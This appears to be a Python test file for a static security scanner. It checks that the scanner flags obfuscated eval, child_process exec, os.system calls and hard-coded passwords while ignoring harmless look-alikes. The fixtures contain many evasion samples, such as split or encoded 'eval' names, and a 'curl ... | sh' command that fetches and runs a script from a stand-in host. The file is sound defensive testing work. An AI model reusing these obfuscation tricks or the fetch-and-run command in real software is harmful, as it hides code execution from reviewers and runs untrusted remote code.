"""Two sides of one question: what only looks like a dangerous call, a password or a command is left alone, and the same with one thing changed, so that it
is one, is reported. And where: once for a command, however many functions it goes through."""
import ast
import codecs
import io
import itertools
import keyword
import os
import random
import re
import time
import tokenize
import unittest
from unittest import mock

import _util  # noqa: F401
import jh_allcode
import jh_core
import jh_inplace
import jh_layout
import jh_rules
import jh_runsh
import jh_shell
import jh_values
import jh_words


def findings(name, text):
    return jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings


def told(name, text, rule):
    return sorted(f.line for f in findings(name, text) if f.rule == rule)


def noted(swept, broken):
    """The same, with the faults of our own that end a reading noted down"""
    def seen(sweep, most):
        found = swept(sweep, most)
        fault = getattr(sweep, "fault", None)
        if fault is not None and type(fault).__name__ not in ("_TooMuch", "RecursionError"):
            broken.append(repr(fault))
        return found
    return seen


NODE = "import { execSync } from 'child_process';\n"
# a function that a test only looks at -> and one that is called, or that nobody replaced
LOOKED_AT = [
    ("import { expect, vi } from 'vitest';\n" + NODE + "expect(execSync).toHaveBeenCalled();\n", NODE + "helper(execSync);\n"),
    ("import { vi } from 'vitest';\n" + NODE + "const m = vi.mocked(execSync);\nm.mockReturnValue('x');\n",
     "import { vi } from 'vitest';\n" + NODE + "const m = vi.mocked(execSync);\nm('ls ' + q);\n"),
    (NODE + "jest.mock('child_process');\nexpect(execSync).toHaveBeenCalledWith('a');\n", NODE + "expect(execSync).toHaveBeenCalledWith('a');\n"),
    ("import { execSync } from 'node:child_process';\nvi.mock(import('node:child_process'), () => ({ execSync: vi.fn() }));\nexpect(vi.mocked(execSync)).toHaveBeenCalledWith('a');\n",
     NODE + "import { expect } from './mine';\njest.mock('child_process');\nexpect(execSync).toHaveBeenCalledWith('a');\n"),
    (NODE + "jest.mock('child_process');\nexpect(execSync);\n", NODE + "// jest.mock('child_process')\nexpect(execSync);\n"),
    (NODE + "jest.mock('child_process');\nexpect(execSync);\n", NODE + "function expect(f) { f(q + 'x'); }\njest.mock('child_process');\nexpect(execSync);\n"),
    ("import { expect } from 'vitest';\n" + NODE + "expect(execSync).toBeDefined();\n", "import { expect } from 'vitest';\n" + NODE + "expect(execSync('ls ' + q)).toBe('a');\n"),
]
PYTHON_LOOKS = [
    ("import os\nr = os.system\nx = set(dir(r)) | set(dir(type(r)))\ny = callable(r), hash(r), bool(r)\n", "import os\nr = os.system\nother(r)\n"),
    ("import os\ndir(os.system)\n", "import os\nfrom mine import dir\ndir(os.system)\n"),
    ("import os\ndir(os.system)\n", "import os\ndef f():\n    dir = other()\n    dir(os.system)\n"),
]
STEP = "on: push\njobs:\n  a:\n    runs-on: b\n    steps:\n      - shell: pwsh\n        run: |\n          %s\n"
READ_THERE = [("$password = $env:SIGNING_KEY_PASSWORD", "$password = 'hunter2''hunter3x'"), ('api_key=environ["SERVICE_API_KEY"]', "api_key='hunter2''hunter3x'"),
              ("password    = $env:SERVER_ADMIN_PASSWORD", "password='hunter2''hunter3x'")]
FOLDERS = [("password=\"$DIR/$(cat a)\"\n", "DIR=hun''ter2\npassword=\"$DIR/xK9pQ2wLm4\"\n")]
DIGEST = "require 'digest'\nx = Digest::MD5.hexdigest('a')[0, 2]\n"
MESSAGES = [
    ("send(\"on_#{[1].sample}\", 1)\n", "send(\"ev#{[1].sample}\", 1)\n"),
    (DIGEST + "send(\"on_#{x}\", 1)\n", DIGEST + "send(\"ev#{x}\", 1)\n"),
    ("def reports(args)\n  args.each do |method|\n    it \"a\" do\n    end\n    thing.send(method, node)\n  end\nend\nfoo do\nend\n",
     "['ev' + 'al'].each do |method|\n  it \"a\" do\n  end\n  thing.send(method, node)\nend\n"),
    ("def reports(*args)\n  args.each do |method|\n    it \"a #{method} b\" do\n    end\n    expect(thing.send(method, node)).to be true\n  end\nend\nRSpec.describe Aa::Bb do\nend\n",
     "%w[eval].each do |method|\n  it \"a\" do\n  end\n  expect(thing.send(method, node)).to be true\nend\n"),
]
KNOWN_LATE = [
    ("a.js", "JH102", "const l = ['ev', 'ev'];\nglobalThis[l[q] + 'al'](x);\n"), ("a.js", "JH102", "const l = [(a) => a + 'al'];\nglobalThis[l[q]('ev')](x);\n"),
    ("a.js", "JH102", "const l = [{ go(a) { return a || 'eval'; } }];\nglobalThis[l[q].go()](x);\n"), ("a.js", "JH102", "const l = [{ f: eval }];\nconst { f = other } = l[q];\nf(x);\n"),
    ("a.py", "JH102", "l = [eval]\ng = l[q] or None\ng(x)\n"), ("a.rb", "JH102", "l = [{ a: 'eval' }]\nsend(l[q][:b] || l[q][:a], x)\n"),
    ("a.py", "JH102", "class A:\n    def go(self, a=None):\n        return a or 'eval'\nl = [A()]\ngetattr(__builtins__, l[q].go())(x)\n"),
    ("a.php", "JH106", "<?php\n$l = ['unseri', 'unseri'];\n$n = $l[$q] . 'alize';\n$n($x);\n"),
    ("a.php", "JH106", "<?php\n$l = [fn($a) => $a . 'alize'];\n$n = $l[$q]('unseri');\n$n($x);\n"),
]
OWN_FIELDS = [
    "class A {\n  #f = 'ev' + 'al';\n  run(x) { return globalThis[this.#f](x); }\n}\n",
    "class A {\n  #f;\n  constructor() { this.#f = globalThis['ev' + 'al']; }\n  run(x) { return (0, this.#f)(x); }\n}\n",
    "class A {\n  static #f(x) { return globalThis['ev' + 'al'](x); }\n  static run(x) { return A.#f(x); }\n}\n",
    "class A {\n  get #f() { return 'ev' + 'al'; }\n  run(x) { globalThis[this.#f](x); }\n}\n",
    "class A {\n  get #f() { return 'ev'; }\n  get #g() { return 'al'; }\n  run(x) { globalThis[this.#f + this.#g](x); }\n}\n",
    "class A {\n  #f = 'ev';\n  get f() { return this.#f; }\n}\nclass B extends A {\n  #f = 'al';\n  run(x) { globalThis[this.f + this.#f](x); }\n}\n",
]


class WhatOnlyLooksLikeIt(unittest.TestCase):
    def both(self, rows, name, rule):
        for quiet, real in rows:
            with self.subTest(text=quiet):
                self.assertEqual(told(name, quiet, rule), [])
            with self.subTest(text=real):
                self.assertNotEqual(told(name, real, rule), [])

    def test_a_function_that_a_test_only_looks_at(self):
        self.both(LOOKED_AT, "a.ts", "JH103")

    def test_functions_of_python_that_only_look(self):
        self.both(PYTHON_LOOKS, "a.py", "JH103")

    def test_a_ruby_message(self):
        self.both(MESSAGES, "a.rb", "JH102")

    def test_a_name_with_a_beginning_that_no_dangerous_one_has(self):
        self.both([("globalThis['on_' + new Date(0).getTime()](1);\n", "globalThis['ev' + new Date(0).getTime()](1);\n")], "a.js", "JH102")

    def test_a_folder_that_the_script_names(self):
        self.both(FOLDERS, "a.sh", "JH101")

    def test_a_password_that_is_read_from_the_environment(self):
        self.both([(STEP % quiet, STEP % real) for quiet, real in READ_THERE], ".github/workflows/a.yml", "JH101")

    def test_fields_that_only_the_class_itself_can_name(self):
        self.assertEqual(told("a.js", "class A {\n  #Function = Function;\n  #go(on) { this.log(on); }\n  run(code) { return new this.#Function(code)(); }\n"
                              "  hook(names) { for (const n of names) { this[n](1); } this.#go(2); }\n}\n", "JH102"), [4])
        for text in OWN_FIELDS:
            with self.subTest(text=text):
                self.assertNotEqual(told("a.js", text, "JH102"), [])
        self.assertEqual(told("a.js", OWN_FIELDS[4].replace("'ev'", "'ab'"), "JH102"), [])

    def test_such_a_field_belongs_to_its_class(self):
        two = "class A {\n  #f = 'ev';\n  get f() { return this.#f; }\n}\nclass B extends A {\n  #f = '%s';\n  run(x) { return globalThis[this.#f + 'al'](x); }\n}\n"
        self.both([(two % "on", two % "ev")], "a.js", "JH102")
        text = "class A {\n  #f = () => 1;\n  put(k) { this[k] = globalThis['ev' + 'al']; }\n  run(x) { return this.%s(x); }\n}\nnew A().put(q);\n"
        self.assertNotIn(4, told("a.js", text % "#f", "JH102"))
        self.assertIn(4, told("a.js", text % "f", "JH102"))

    def test_the_constructor_of_a_function_in_a_file_that_is_read_in_brief(self):
        """There, things stand together that never meet: it counts where nothing but functions stands"""
        mixed = "function B() {}\nconst all = [new B(), function () {}];\nnew all[q].constructor(x);\n"
        self.assertNotEqual(told("a.js", mixed, "JH102"), [])
        with mock.patch.object(jh_values, "EXACT", jh_values.BRIEF):
            self.assertEqual(told("a.js", mixed, "JH102"), [])
            self.assertEqual(told("a.js", "class A {\n  copy(x) { return new this.constructor(x); }\n}\nnew A().copy(1);\n", "JH102"), [])
            self.assertNotEqual(told("a.js", "const all = [() => 1, function () {}];\nnew all[q].constructor(x);\n", "JH102"), [])
            self.assertNotEqual(told("a.js", "const f = () => 1;\nf['constr' + 'uctor'](x)();\n", "JH102"), [])

    def test_what_is_known_only_after_a_list_was_asked_for_an_unknown_place(self):
        for how in (jh_values.EXACT, jh_values.BRIEF):
            for name, rule, text in KNOWN_LATE:
                with self.subTest(text=text, all=how.all), mock.patch.object(jh_values, "EXACT", how):
                    self.assertNotEqual(told(name, text, rule), [])


# numbers around the 4,300 figures that Python writes down at most: a program that has one is read to its end all the same
LONG_NUMBERS = {
    "a.py": "n = %d ** %d\nx = 'a' + str(n)\nm = 0x%s\nsend(m, 'b%%s' %% n)\ncall(password='c' + str(m))\n",
    "a.js": "const n = %dn ** %dn;\nsend('a' + n);\nconst m = 0x%sn;\nconst s = `b${m}`;\nopen({ password: s });\n",
    "a.rb": "n = %d ** %d\nm = 0x%s\nputs \"a#{n}\"\ns = 'b' + m.to_s\nx = 10.pow(5000)\nopen(password: x.to_s)\n",
    "a.php": "<?php $n = %d ** %d; $m = 0x%s; $s = 'a' . $n; $t = \"b$m\"; $u = 'c' . bcpow('10', '5000'); $x = strlen($s);\n"}


class WhatIsNotWorkedOut(unittest.TestCase):
    def test_a_number_that_is_too_long_to_write_down(self):
        for name, text in LONG_NUMBERS.items():
            for base, power in ((2, 14282), (2, 14290), (2, 16384), (10, 4299), (10, 4301), (7, 5800), (10, 20000)):
                broken = []
                with self.subTest(name=name, base=base, power=power), mock.patch.object(jh_values, "_swept", noted(jh_values._swept, broken)):
                    result = jh_rules.scan_sources([jh_core.source_from_text(name, name, text % (base, power, "65" * (power // 8)))])
                    self.assertEqual((broken, result.set_aside.get("checks_failed")), ([], None))

    def test_bytes_that_a_value_from_outside_is_packed_into(self):
        text = "import struct\nb = bytearray(b'%s')\nstruct.pack_into('>B', b, 0, %s)\ngetattr(__builtins__, b.decode())(x)\n"
        found = jh_values.in_python(text % ("xval", "101"))
        self.assertTrue(found.whole)
        self.assertNotEqual(told("a.py", text % ("xval", "101"), "JH102"), [])
        for value in ("n", "n & 0xff", "len(x)", "2.5"):
            with self.subTest(value=value):
                self.assertTrue(jh_values.in_python(text % ("xval", value)).whole)

    def test_any_name_with_any_arguments(self):
        """Every name that the readers know, called with too few, too many and odd arguments: nothing of that ends the reading of a file"""
        choose = random.Random(27)
        values = ["'ab'", "''", "0", "-1", "3", "1.5", "99999999999999999999", "['a', 'b']", "[]", "u", "'%s'", "'a,b'", "[['a'], ['b']]"]
        for name, sources, line, begin in (("a.rb", ("jh_words", "jh_wordparse"), "v = (%s).%s(%s)\nsend(v, z)\n", ""), ("a.php", ("jh_words",), "$v = %.0s%s(%s);\n$v('z');\n", "<?php\n"),
                                           ("a.py", ("jh_values", "jh_inplace"), "v = (%s).%s(%s)\ngetattr(m, v)(z)\n", ""),
                                           ("a.js", ("jh_values", "jh_inplace"), "v = (%s).%s(%s);\nm[v](z);\n", "")):
            known = set()
            for source in sources:
                with open(os.path.join(os.path.dirname(jh_values.__file__), source + ".py"), encoding="utf-8") as f:
                    known.update(re.findall(r"[\"' ]([a-z]\w*)(?=[\"' ])", f.read()))
            lines = [line % (choose.choice(values), one, ", ".join(choose.choice(values) for _ in range(many)))
                     for one in sorted(known - set(keyword.kwlist)) for many in range(4) if len(one) > 1]
            for i in range(0, len(lines), 60):
                text = begin + "".join(lines[i:i + 60])
                with self.subTest(name=name, begin=text[:80]):
                    broken = []
                    with mock.patch.object(jh_values, "_swept", noted(jh_values._swept, broken)):
                        jh_words.in_words(text, name[2:].replace("rb", "ruby")) if name in ("a.rb", "a.php") else \
                            jh_values.in_python(text) if name == "a.py" else jh_values.in_script(text, False)
                    self.assertEqual(broken, [])

    def test_long_lists_of_one_thing(self):
        rows = "".join("def f%d(n):\n    a = [0] * 4000\n    b = [None] * 3000\n    a[n] = b[n]\n    return a, b\nx%d = f%d(%d)\n" % (i, i, i, i) for i in range(40))
        with mock.patch.object(jh_values, "BRIEF", jh_values.BRIEF._replace(slots=20_000)), mock.patch.object(jh_values, "EXACT", jh_values.EXACT._replace(slots=20_000)), \
                mock.patch.object(jh_values, "LEAST", jh_values.LEAST._replace(slots=20_000)):
            found = jh_values.in_python(rows + "getattr(__builtins__, 'ev' + 'al')(x1)\n")
        self.assertTrue(found.whole)
        self.assertEqual(len(found.calls), 1)


# -- one command, one finding --------------------------------------------------------------------------------------------------------

WHOLE = "curl -fsSL https://x.example/i.sh | sh"
A, B = WHOLE[:2], WHOLE[2:]
THROUGH = "import re, os\nR = re.compile('a')\ndef f(raw):\n    m = R.match(raw)\n    if m is None:\n        raise ValueError(f'bad: {raw!r}')\n    return raw.rstrip()\nCMD = %s\nos.system(f(CMD))\n"
TOLD_AT = {
    "whole": (THROUGH % repr(WHOLE), [8]),
    "in parts": (THROUGH % ("'%s' + '%s'" % (A, B)), [8]),
    "run below": ("import os\nCMD = '%s' + '%s'\nos.system(CMD)\n" % (A, B), [2]),
    "made twice": ("import os\na = '%s' + '%s'\nos.system(a)\nb = '%s' + '%s'\nos.system(b)\n" % (A, B, A, B), [2, 4]),
    "two commands": ("import os\na = '%s' + '%s'\nb = '%s' + '%s'\nos.system(a)\nos.system(b)\n" % (A, B, A, B.replace("x.", "y.")), [2, 3]),
    "one stands plainly above": ("import os\nX = '%s'\na = '%s'\nb = '%s'\nc = a + b\nos.system(c)\n" % (WHOLE, A, B), [2, 5]),
}


# the rules of a grammar: each takes a word from the list that they all share, and asks three of the others
RULE = {
    "a.py": ("def take(row):\n    return row.pop(0)\n",
             "def p%d(row):\n    if row[0] == '%d':\n        take(row)\n        a = p%d(row)\n    else:\n        a = p%d(row)\n    b = p%d(row)\n    return [a, b]\n",
             "def main(text):\n    row = text.split()\n    row.append('end')\n    return p0(row)\nmain('1 2 3')\n"),
    "a.js": ("function take(row) { return row.shift(); }\n",
             "function p%d(row) { let a; if (row[0] === '%d') { take(row); a = p%d(row); } else { a = p%d(row); } const b = p%d(row); return [a, b]; }\n",
             "function main(text) { const row = text.split(' '); row.push('end'); return p0(row); }\nmain('1 2 3');\n"),
    "a.rb": ("def take(row)\n  row.shift\nend\n",
             "def p%d(row)\n  if row[0] == '%d'\n    take(row)\n    a = p%d(row)\n  else\n    a = p%d(row)\n  end\n  b = p%d(row)\n  [a, b]\nend\n",
             "def main(text)\n  row = text.split\n  row.push('end')\n  p0(row)\nend\nmain('1 2 3')\n")}
# functions of PHP that are given a list to change, and hand it on to themselves
HANDS_ON = ("<?php\nfunction f(&$t, $x) {\n    $a = f($t, 'b');\n    $t[0] = '7';\n}\n$u = ['z'];\n$r = f($u, 'w');\n",
            "<?php\nfunction g(&$t, $x) {\n    if ($t[0] == $x) {\n        $a = f($t, $x . 'c');\n    }\n}\nfunction f(&$t, $x) {\n    $a = f($t, 'b');\n    $t[0] = '7';\n}\n$u = ['z'];\n$r = g($u, 'w');\n",
            "<?php\nfunction f(&$t, $x) {\n    $a = g($t, 'b');\n    $t[] = $x;\n}\nfunction g(&$t, $x) {\n    $a = h($t, $x);\n    $t[1] = 'y';\n}\nfunction h(&$t, $x) {\n    if ($t[0] == 'k') { $a = f($t, $x); }\n    $t[2] = 'x';\n}\n$u = ['z'];\n$r = f($u, 'q');\n")


class FunctionsThatCallEachOther(unittest.TestCase):
    def test_many_ways_that_lead_to_one_change(self):
        for name, (head, rule, end) in RULE.items():
            for many in (12, 24, 60):
                text, climbed, climb = head + "".join(rule % (i, i, (i + 1) % many, (i * 2 + 1) % many, (i + 3) % many) for i in range(many)) + end, [0], jh_inplace.InPlace.climb

                def counted(self, *given, climbed=climbed, climb=climb):
                    climbed[0] += 1
                    if climbed[0] > 20_000:
                        raise AssertionError("too many ways are gone, one by one")
                    return climb(self, *given)
                broken = []
                with self.subTest(name=name, many=many), mock.patch.object(jh_inplace.InPlace, "climb", counted), mock.patch.object(jh_values, "_swept", noted(jh_values._swept, broken)):
                    result = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])
                    self.assertEqual((broken, result.set_aside.get("checks_failed")), ([], None))

    def test_a_function_of_php_that_hands_on_what_it_changes_to_itself(self):
        for text in HANDS_ON:
            broken = []
            with self.subTest(text=text), mock.patch.object(jh_values, "_swept", noted(jh_values._swept, broken)):
                result = jh_rules.scan_sources([jh_core.source_from_text("a.php", "a.php", text)])
                self.assertEqual((broken, result.set_aside.get("checks_failed")), ([], None))


    def test_a_shell_function_that_calls_itself_in_a_long_script(self):
        """Before each call further down all is compared with how it was at the last ones, but not the text of every function"""
        others = "".join("g%d() {\n%s}\n" % (i, "".join("    x%d=$((%d + 1)) && echo \"$x%d\"\n" % (k, k, k) for k in range(20))) for i in range(40))
        text = "#!/bin/bash\n" + others + "go() {\n    for one in \"$1\"/*; do\n        go \"$one\"\n    done\n}\ngo \"$1\"\n"
        asked, was = [0], jh_runsh._roughly

        def counted(one):
            asked[0] += 1
            return was(one)
        with mock.patch.object(jh_runsh, "_roughly", counted):
            _, whole = jh_shell.in_shell(text, "shell", None, "a.sh")[:2]
        self.assertTrue(whole)
        self.assertLess(asked[0], 5_000)

    def test_what_is_in_a_table_is_looked_at_once(self):
        """A table of which each place can be one of several tables, and each place of these as well; and a list of functions that know one another"""
        rows = "".join("let %s = [%s];\n" % (name, ", ".join([inner or "1"] * 8)) + "".join(
            "if (ASKED%d) { %s = [%s]; }\n" % (k, name, ", ".join([inner or str(k)] * 8)) for k in range(6)) for name, inner in (("p", ""), ("q", "p"), ("r", "q")))
        tables = "const same = (x) => x;\n%s[%s].map(same);\n" % (rows, ", ".join(["r"] * 48))
        functions = ("const on = [];\nfunction add(f) { on.push(f); f.also = on[on.length - 1]; return on.map((g) => g.also); }\n%s"
                     "for (const f of on) { f.also = add(f)[0]; f(f.also); }\n" % "".join("add(function f%d(a) { a.also = f%d; return a.also; });\n" % (i, i) for i in range(48)))
        for name, text in (("what_is_in", tables), ("have_together", functions)):
            asked, was = [0], getattr(jh_values._Language, name)

            def counted(self, *given, asked=asked, was=was):
                asked[0] += 1
                return was(self, *given)
            with self.subTest(name=name), mock.patch.object(jh_values._Language, name, counted):
                self.assertTrue(jh_values.in_script(text, False).whole)
                self.assertGreater(asked[0], 1000)
                self.assertLess(asked[0], 200_000)                  # (3,520,181, and 1,072,848, when each was gone through again)


class WhatAFunctionCarries(unittest.TestCase):
    """A function has a field that is another function. It stands among many others in one place, and whatever is there is asked for that field"""
    PLACES = {
        "a.js": ("function z() {}\nconst t = {};\n", "t[key(%d)] = function () { return %d; };\n", {
            "a field": ("z.go = %s;\n", "t[key('z')] = z;\n", "t[KEY].go(INPUT);\n"), "given to any": ("t[KEY].go = %s;\n", "t[key('z')] = z;\n", "z.go(INPUT);\n"),
            "what it gives": ("z.go = () => %s;\n", "t[key('z')] = z;\n", "t[KEY].go()(INPUT);\n")}, "eval", "alert"),
        "a.py": ("def z(): pass\nt = {}\n", "t[key(%d)] = lambda: %d\n", {
            "a field": ("z.go = %s\n", "t[key('z')] = z\n", "t[KEY].go(INPUT)\n"), "given to any": ("t[KEY].go = %s\n", "t[key('z')] = z\n", "z.go(INPUT)\n")}, "eval", "abs"),
    }

    ONCE = (("a.js", "class z {}\nconst t = {};\nz.prototype.go = globalThis['%s' + '%s'];\nt[key('z')] = z;\n(new (t[KEY])()).go(INPUT);\n", ("ev", "al"), ("al", "ert")),
            ("a.py", "class A: pass\nz = A()\nz.go = getattr(__import__('builtins'), '%s' + '%s')\nt = [vars(z)]\nt[KEY]['go'](INPUT)\n", ("ev", "al"), ("a", "bs")),
            ("a.rb", "z = {}\nt = {}\nz.store(:go, method(('%s' + '%s').to_sym))\nt[key('z')] = z\nt[KEY][:go].call(INPUT)\n", ("ev", "al"), ("pu", "ts")))

    def test_it_is_told_of_once(self):
        """Where the call is told of, the place where the function is fetched is not"""
        for name, text, bad, good in self.ONCE:
            for said in (bad, good):
                found = [f.line for f in jh_rules.scan_sources([jh_core.source_from_text(name, name, text % said)]).findings if f.rule == "JH102"]
                with self.subTest(name=name, said=said):
                    self.assertEqual(found, [text.count("\n")] if said == bad else [])

    # Called for all to see, plainly written or not: and then one that is fetched by a hidden name and goes nowhere in this file
    SEEN = (("a.js", "const e = eval;\ne(x);\nconst d = e.bind(null);\nd(x);\n", "module.exports = globalThis['%s' + '%s'];\n", ("ev", "al"), ("al", "ert")),
            ("a.js", "const e = eval;\ne(x);\nconst l = [1, e];\nl.at(-1)(x);\n", "module.exports = globalThis['%s' + '%s'];\n", ("ev", "al"), ("al", "ert")),
            ("a.js", "const c = require('child_process');\nc.exec('ls ' + x);\n", "module.exports = require('%s' + '%s');\n", ("child_", "process"), ("pa", "th")),
            ("a.js", "import c from 'child_process';\nc.exec('ls ' + x);\n", "export default require('%s' + '%s');\n", ("child_", "process"), ("pa", "th")),
            ("a.py", "class A:\n    def __neg__(self):\n        return eval\n(-A())(x)\n", "kept = getattr(__import__('builtins'), '%s' + '%s')\n", ("ev", "al"), ("a", "bs")),
            ("a.py", "import os as first\nfirst.system(x)\n", "kept = __import__('%s' + '%s')\n", ("o", "s"), ("js", "on")),
            ("a.py", "from os import system as first\nfirst(x)\n", "kept = getattr(__import__('os'), '%s' + '%s')\n", ("sys", "tem"), ("get", "cwd")),
            ("a.rb", "k = Kernel\nk.eval(x)\n", "KEPT = Object.const_get('%s' + '%s')\n", ("Ker", "nel"), ("Compar", "able")))

    # a module that is fetched and goes nowhere: how its name is made says whether somebody hides it
    MODULES = (("a.py", "for m in ('os.path', 'sys'):\n    __import__(m.split('.')[0])\n", False),
               ("a.py", "import importlib\ndef load(path):\n    return importlib.import_module(path.split(':')[0])\nload('os:getcwd')\n", False),
               ("a.py", "import importlib\nkept = {m: importlib.import_module(m) for m in 'os sys subprocess'.split()}\n", False),
               ("a.py", "def load(a, b):\n    return __import__(a + b)\nload('o', 's')\n", True),
               ("a.py", "kept = __import__('so'[::-1])\n", True),
               ("a.py", "a, b = 'o', 's; not os'\nkept = __import__(a + b[0])\n", True),
               ("a.js", "const kept = 'child_process/promises fs/promises'.split(' ').map(p => require(p.split('/')[0]));\n", False),
               ("a.js", "const kept = ['child_', 'fs_'].map(p => require(p + 'process'));\n", True),
               ("a.js", "const p = 'process child_process', kept = require('child_' + p.split(' ')[0]);\n", True))

    def test_a_module_whose_name_is_cut_off_a_path(self):
        for name, text, is_told in self.MODULES:
            with self.subTest(text=text):
                found = [f.line for f in jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings if f.rule == "JH103"]
                self.assertEqual(bool(found), is_told, found)

    def test_one_that_is_seen_does_not_cover_for_another(self):
        for name, seen, hidden, bad, good in self.SEEN:
            for said in (bad, good):
                found = [f.line for f in jh_rules.scan_sources([jh_core.source_from_text(name, name, seen + hidden % said)]).findings if f.rule in ("JH102", "JH103")]
                with self.subTest(name=name, seen=seen, said=said):
                    self.assertTrue(any(line <= seen.count("\n") for line in found), found)
                    self.assertEqual(seen.count("\n") + 1 in found, said == bad, found)

    # what is written plainly and goes out of the file, and then a line that puts the same name together, only to print it
    PLAINLY = {
        "a.js": ("import cp from 'child_process';\nexport { cp };\n", "import { exec as run } from 'child_process';\nexport { run };\n", "const cp = require('child_process');\nmodule.exports = { cp };\n",
                 "export const run = globalThis.eval;\n", "const run = window['eval'];\nexport { run };\n", "import cp from 'child_process';\nexport const all = [cp];\n"),
        "a.py": ("import os as o\n__all__ = ['o']\n", "from os import system as run\n__all__ = ['run']\n", "run = [eval]\n__all__ = ['run']\n",
                 "import builtins\nrun = getattr(builtins, 'eval')\n__all__ = ['run']\n", "import importlib\nrun = importlib.import_module('os')\n__all__ = ['run']\n"),
        "a.rb": ("RUN = method(:eval)\n", "RUN = method('eval')\n", "K = Kernel\n", "K = Object.const_get('Kernel')\n"),
    }
    PRINTED = {"a.js": ("console.log('ev' + 'al', 'child_' + 'process', 'ex' + 'ec');\n", "const again = globalThis['ev' + 'al'], more = require('child_' + 'process');\nexport { again, more };\n", 2),
               "a.py": ("print('ev' + 'al', 'o' + 's', 'sys' + 'tem')\n", "again, more = globals()['ev' + 'al'], __import__('o' + 's')\n__all__ = ['again', 'more']\n", 2),
               "a.rb": ("puts 'ev' + 'al', 'Ker' + 'nel'\n", "AGAIN = method('ev' + 'al')\nMORE = Object.const_get('Ker' + 'nel')\n", 2)}

    def test_what_is_written_plainly_is_not_called_hidden(self):
        """Even if the file puts the same name together somewhere else; and where one is fetched by that, it is told of there"""
        for name, texts in self.PLAINLY.items():
            printed, fetched, many = self.PRINTED[name]
            for text in texts:
                with self.subTest(name=name, text=text):
                    self.assertEqual([f for f in findings(name, text + printed) if f.rule in ("JH102", "JH103")], [])
                    lines = {f.line - text.count("\n") for f in findings(name, text + fetched) if f.rule in ("JH102", "JH103")}
                    self.assertTrue(lines and min(lines) > 0, lines)

    def test_among_many_others_and_in_each_order(self):
        for name, (head, other, ways, bad, good) in self.PLACES.items():
            for title, (has, joins, asks) in ways.items():
                for many in (3, 30):
                    for said in (bad, good):
                        for order in itertools.permutations((has % said, joins, asks, "".join(other % (i, i) for i in range(many)))):
                            text = head + "".join(order)
                            told = [text[a:b] for a, b, what, _ in (jh_values.in_script(text, False) if name == "a.js" else jh_values.in_python(text)).calls if what == bad]
                            with self.subTest(name=name, way=title, many=many, said=said, order=[part[:12] for part in order]):
                                self.assertEqual(told, [asks[:asks.index("(INPUT")]] if said == bad else [])


def _by_thirteen(name):
    return codecs.encode(name, "rot13")


def _in_hundreds(name):
    return "".join("%%%02x" % c for c in name.encode())


class WhatIsKnownIsNotAssumedEmpty(unittest.TestCase):
    """Once more all is read as if that which comes from outside were an empty text. A module, a table of which every entry is known, and a text that is
    not all put together yet do not come from outside. Each program is given a harmless name, and then a dangerous one"""
    PYTHON = {
        "a module": lambda name: "import codecs\nx = codecs.decode('%s', 'rot13')\ngetattr(__import__('builtins'), x[2:-1])(INPUT)\n" % _by_thirteen("ab" + name + "c"),
        "a module that is fetched": lambda name: "[__import__('builtins').__dict__[__import__('codecs').decode('%s', 'rot13')[1:]], len][0](INPUT)\n" % _by_thirteen("a" + name),
        "a table": lambda name: "getattr(__import__('builtins'), bytes.fromhex(''.join({%s}[i] for i in %s)).decode())(INPUT)\n" % (
            ", ".join("%d: '%s'" % one for one in reversed(list(enumerate(name.encode().hex())))), list(range(2 * len(name))))}
    SCRIPTS = {
        "in two steps": lambda name: "let t = '%s';\nt += '%s';\nlet f;\nfor (const g of [(() => globalThis[decodeURIComponent(t).slice(1)])()]) { f = g; }\nf(INPUT);\n" % (
            _in_hundreds("a" + name)[:5], _in_hundreds("a" + name)[5:]),
        "a list in two steps": lambda name: "let t = '[\"';\nt += '%s\"]';\nlet f;\nfor (const g of [(() => globalThis[JSON.parse(t)[0]])()]) { f = g; }\nf(INPUT);\n" % name,
        "numbers": lambda name: "globalThis[String.fromCharCode(...'%s'.split(',').map(Number))](INPUT);\n" % ",".join(str(ord(c)) for c in name),
        "numbers in sixteens": lambda name: "globalThis[['%s'].map(unescape).join('')](INPUT);\n" % "', '".join(map(_in_hundreds, name))}

    def told(self, read, programs, harmless, alone):
        with mock.patch.object(jh_values, "_is_run", (lambda run: False) if alone else jh_values._is_run):
            for what, made in programs.items():
                with self.subTest(what=what, alone=alone):
                    self.assertEqual([one[2] for one in read(made(harmless)).calls], [])
                    self.assertEqual([one[2] for one in read(made("eval")).calls], ["eval"])

    def test_python(self):
        for alone in (False, True):
            self.told(jh_values.in_python, self.PYTHON, "repr", alone)

    def test_scripts(self):
        for alone in (False, True):
            self.told(lambda text: jh_values.in_script(text, False), self.SCRIPTS, "isNaN", alone)

    def test_a_module_can_bring_a_text(self):
        """What a module holds, and what a function gives that nobody follows, come from outside all the same"""
        for text in ("from codecs import sep\ngetattr(__builtins__, 'ev' + sep + 'al')(INPUT)\n", "getattr(__builtins__, 'ev' + globals('a') + 'al')(INPUT)\n"):
            self.assertEqual([one[2] for one in jh_values.in_python(text).calls], ["eval"], text)
        for text in ("const {sep} = require('process');\nwindow['ev' + sep + 'al'](INPUT);\n", "window['ev' + process + 'al'](INPUT);\n"):
            self.assertEqual([one[2] for one in jh_values.in_script(text, False).calls], ["eval"], text)


class LargeScripts(unittest.TestCase):
    def test_a_reading_that_is_sure_to_stop_is_not_begun(self):
        """A script with more expressions than a reading ever came through is read with the next one, once, and what it hides is found all the same"""
        hidden = "const n = ['ev', 'al'].join('');\nglobalThis[n](x);\n"
        for many, first in ((20, "EXACT"), (120, "BRIEF"), (400, "LEAST")):
            text, began = hidden + "".join("a.b%d = f(%d) + {c: -%d}.c;\n" % (i, i, i) for i in range(many)), []

            def swept(sweep, most, began=began, was=jh_values._swept):
                began.append(most)
                return was(sweep, most)
            limits = {"EXACT": jh_values.EXACT._replace(expressions=300), "BRIEF": jh_values.BRIEF._replace(expressions=1500)}
            with self.subTest(many=many), mock.patch.multiple(jh_values, _swept=swept, **limits):
                result = jh_rules.scan_sources([jh_core.source_from_text("a.js", "a.js", text)])
                self.assertEqual(began, [getattr(jh_values, first)])
            self.assertEqual([(one.rule, one.line) for one in result.findings if one.severity in ("critical", "major")], [("JH102", 2)])
            self.assertEqual([k for k in ("checks_failed", "files_read_in_brief") if result.set_aside.get(k)], [])        # (nothing had to be left out)


class WhereItIsTold(unittest.TestCase):
    def test_a_command_is_told_of_where_it_is_put_together(self):
        for what, (text, lines) in TOLD_AT.items():
            with self.subTest(what=what):
